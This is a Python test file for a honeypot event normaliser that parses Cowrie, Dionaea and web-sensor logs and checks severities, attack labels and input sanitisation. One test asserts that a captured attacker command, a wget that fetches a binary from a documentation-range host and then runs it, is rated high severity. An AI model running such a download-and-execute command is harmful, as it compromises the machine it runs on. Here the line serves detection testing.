"""Parsing raw honeypot output into NormalizedEvent (no database)."""

from __future__ import annotations

import json
from datetime import datetime, timedelta

from backend.services import normalizer as n


def parsed(lines):
    return [ev for line in lines if (ev := n.from_cowrie_line(line, "cowrie-01")) is not None]


def test_cowrie_sample_keeps_only_tracked_events(cowrie_lines):
    events = parsed(cowrie_lines)
    ids = [ev.event_id for ev in events]
    # client.version / client.kex / log.closed, a non-JSON line and a bad IP are dropped
    assert "cowrie.client.version" not in ids
    assert "cowrie.client.kex" not in ids
    assert "cowrie.log.closed" not in ids
    assert len(events) == 16
    assert ids.count("cowrie.session.closed") == 2
    assert {ev.src_ip for ev in events} == {"203.0.113.10", "198.51.100.7", "192.0.2.66"}


def test_cowrie_login_and_download_fields(cowrie_lines):
    events = {(ev.session_id, ev.event_id, ev.timestamp): ev for ev in parsed(cowrie_lines)}
    success = next(ev for ev in events.values() if ev.event_id == "cowrie.login.success")
    assert (success.username, success.password) == ("root", "123456")
    assert success.attack_type == "SSH Login" and success.severity == "high"
    assert success.counter == n.LOGIN_SUCCESS

    dl = next(ev for ev in events.values() if ev.event_id == "cowrie.session.file_download")
    assert dl.sha256 == "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
    assert dl.url == "http://198.51.100.23/x86"
    assert dl.attack_type == "Malware Download"

    connect = next(ev for ev in events.values() if ev.event_id == "cowrie.session.connect")
    assert (connect.protocol, connect.src_port, connect.dst_port) == ("ssh", 50122, 2222)
    assert connect.timestamp == datetime(2026, 12, 1, 10, 0, 0)  # naive UTC


def test_dangerous_commands_are_high_severity(cowrie_lines):
    commands = {ev.command: ev.severity for ev in parsed(cowrie_lines) if ev.command}
    assert commands["uname -a"] == "medium"
    assert commands["cd /tmp; wget http://198.51.100.23/x86; chmod +x x86; ./x86"] == "high"


def test_session_closed_is_not_an_event_row(cowrie_lines):
    closed = [ev for ev in parsed(cowrie_lines) if ev.event_id == "cowrie.session.closed"]
    assert all(not ev.stored and ev.duration is not None for ev in closed)


def test_hostile_values_are_kept_verbatim_but_bounded():
    line = json.dumps(
        {
            "eventid": "cowrie.command.input",
            "session": "abc123",
            "src_ip": "203.0.113.9",
            "timestamp": "2026-12-01T10:00:00Z",
            "input": "A" * 10_000 + "\x00",
        }
    )
    ev = n.from_cowrie_line(line, "cowrie-01")
    assert ev is not None and len(ev.command) == 4096 and "\x00" not in ev.command


def test_parse_timestamp_variants():
    assert n.parse_timestamp("2026-12-01T10:00:00+02:00") == datetime(2026, 12, 1, 8, 0, 0)
    assert n.parse_timestamp(0) == datetime(1970, 1, 1)
    now = n.utcnow()
    for bad in (None, "", "yesterday", True, (now + timedelta(days=2)).isoformat()):
        assert abs(n.parse_timestamp(bad) - now) < timedelta(seconds=5)


def test_ip_helpers():
    assert n.normalize_ip(" 2001:DB8::1 ") == "2001:db8::1"
    assert n.normalize_ip("999.1.1.1") is None
    assert n.is_public_ip("8.8.8.8")
    assert not n.is_public_ip("10.0.0.1")
    assert not n.is_public_ip("203.0.113.5")  # documentation range


def test_derived_session_id_hides_ip_and_buckets_time():
    t = datetime(2026, 12, 1, 10, 0, 0)
    a = n.derived_session_id("web-01", "203.0.113.5", t)
    assert "203.0.113.5" not in a
    assert a == n.derived_session_id("web-01", "203.0.113.5", t + timedelta(minutes=20))
    assert a != n.derived_session_id("web-01", "203.0.113.5", t + timedelta(minutes=40))
    assert a != n.derived_session_id("web-01", "203.0.113.6", t)


DIONAEA_ROW = {
    "connection": 7,
    "connection_type": "accept",
    "connection_transport": "tcp",
    "connection_protocol": "smbd",
    "connection_timestamp": 1764583200.5,  # 2025-12-01 10:00:00.5 UTC
    "local_host": "172.20.0.6",
    "local_port": 445,
    "remote_host": "198.51.100.9",
    "remote_port": 50000,
}


def test_dionaea_connection_mapping():
    ev = n.from_dionaea_connection(DIONAEA_ROW, "dionaea-01")
    assert ev.event_id == "dionaea.connection.smb"
    assert ev.attack_type == "SMB Probe" and ev.severity == "medium"
    assert ev.session_id == "dionaea-7-1764583200"
    assert (ev.src_ip, ev.dst_port) == ("198.51.100.9", 445)


def test_dionaea_logins_get_distinct_timestamps():
    row = {**DIONAEA_ROW, "connection_protocol": "mssqld", "local_port": 1433}
    logins = [{"login_username": "sa", "login_password": p} for p in ("", "sa", "123456")]
    events = [n.from_dionaea_login(row, lg, i, "dionaea-01") for i, lg in enumerate(logins)]
    assert len({ev.timestamp for ev in events}) == 3
    assert {ev.attack_type for ev in events} == {"MSSQL Brute Force"}
    assert [ev.password for ev in events] == [None, "sa", "123456"]


def test_dionaea_download_uses_md5():
    row = {**DIONAEA_ROW, "download": 1, "download_url": "smb://x/y.exe", "download_md5_hash": "A" * 32}
    ev = n.from_dionaea_download(row, "dionaea-01")
    assert ev.md5 == "a" * 32 and ev.sha256 is None
    assert ev.counter == n.DOWNLOAD


def test_ingest_web_family():
    ev = n.from_ingest(
        {
            "eventid": "web.login.failed",
            "src_ip": "203.0.113.50",
            "sensor": "web-01",
            "dst_port": 443,
            "username": "admin",
            "password": "hunter2",
            "path": "/wp-login.php",
        }
    )
    assert ev.attack_type == "Web Brute Force"
    assert ev.protocol == "https" and ev.counter == n.LOGIN_FAILED
    assert ev.session_id.startswith("web-01-")
    assert json.loads(ev.raw_json)["path"] == "/wp-login.php"


def test_ingest_unknown_family_is_classified_and_label_sanitised():
    ev = n.from_ingest(
        {
            "eventid": "rdp.auth.attempt",
            "src_ip": "203.0.113.51",
            "username": "Administrator",
            "attack_type": "<script>RDP</script> Brute",
        }
    )
    assert ev.counter == n.LOGIN_FAILED
    assert "<" not in ev.attack_type and ev.attack_type.startswith("script")


def test_ingest_dionaea_family():
    ev = n.from_ingest(
        {"eventid": "dionaea.download.complete", "src_ip": "203.0.113.52", "md5": "b" * 32, "dst_port": 445}
    )
    assert ev.counter == n.DOWNLOAD and ev.md5 == "b" * 32 and ev.protocol == "smb"


def test_ingest_cowrie_untracked_is_ignored():
    assert n.from_ingest({"eventid": "cowrie.client.kex", "src_ip": "203.0.113.53"}) is None


def test_max_severity_and_priority():
    assert n.max_severity("medium", "low") == "medium"
    assert n.max_severity(None, "bogus") == "low"
    assert n.attack_priority("Malware Download") > n.attack_priority("SSH Login")
    assert n.attack_priority("FTP Brute Force") > n.attack_priority("FTP Probe")
